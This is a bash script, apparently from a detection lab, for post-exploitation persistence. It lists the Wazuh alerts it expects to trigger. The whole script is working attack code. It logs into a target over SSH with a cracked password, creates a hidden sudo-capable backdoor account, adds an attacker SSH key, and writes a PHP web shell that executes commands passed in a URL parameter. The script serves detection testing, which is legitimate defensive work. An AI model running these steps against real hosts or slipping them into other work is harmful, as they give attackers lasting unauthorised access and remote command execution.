#!/usr/bin/env bash
# Scenario 4 - Post exploitation with the cracked account: backdoor user, sudo, SSH key, web shell.
# ATT&CK T1136.001, T1098, T1098.004, T1505.003
# Expected: Wazuh 100102, 100103, 100104 (FIM /etc/passwd), 100105 (web shell)
. /attacks/lib.sh
PASS=${PASS:-summer2024}
banner "Login as deploy and create persistence"
sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no deploy@"$TARGET" "
  echo '$PASS' | sudo -S useradd -m -s /bin/bash svc-backup
  echo '$PASS' | sudo -S usermod -aG sudo svc-backup
  mkdir -p ~/.ssh && echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILabAttackerKeyOnlyForTheLab attacker@kali' >> ~/.ssh/authorized_keys
  echo '$PASS' | sudo -S sh -c \"echo '<?php system(\\\$_GET[\\\"c\\\"]); ?>' > /var/www/html/.status.php\"
  id svc-backup"
